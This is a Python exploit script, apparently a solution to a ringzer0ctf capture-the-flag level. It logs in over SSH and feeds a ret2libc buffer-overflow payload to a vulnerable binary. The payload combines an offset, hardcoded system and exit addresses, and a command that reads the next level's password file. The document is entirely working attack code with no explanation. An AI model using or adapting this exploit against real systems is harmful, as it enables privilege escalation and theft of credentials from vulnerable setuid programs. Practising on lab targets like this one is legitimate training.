#!/usr/bin/env python3
import paramiko, shlex
from pwn import p32
OFFSET=1036; SYSTEM=0xb7e24040; EXIT=0xb7e16990; ARG=0xbffff490
CMD=b'id; ls -l /home/level2/.pass; cat /home/level2/.pass #'
payload=CMD+b'A'*(OFFSET-len(CMD))+p32(SYSTEM)+p32(EXIT)+p32(ARG)
print('null?',b'\0' in payload,'nl?',b'\n' in payload,'len',len(payload))
py="import sys,subprocess,binascii;p=binascii.unhexlify(sys.argv[1]);q=subprocess.Popen(['/levels/level1',p],stdout=subprocess.PIPE,stderr=subprocess.PIPE);o,e=q.communicate();print repr(o);print repr(e)"
q=lambda s:"'"+s.replace("'","'\\''")+"'"
c=paramiko.SSHClient(); c.set_missing_host_key_policy(paramiko.AutoAddPolicy())
c.connect('challenges.ringzer0ctf.com',port=10080,username='level1',password='level1',timeout=12)
stdin, stdout, stderr=c.exec_command("/usr/bin/python2 -c %s %s 2>&1"%(q(py),payload.hex()),timeout=10)
print(stdout.read().decode('latin-1','replace'))
print(stderr.read().decode('latin-1','replace'))
c.close()
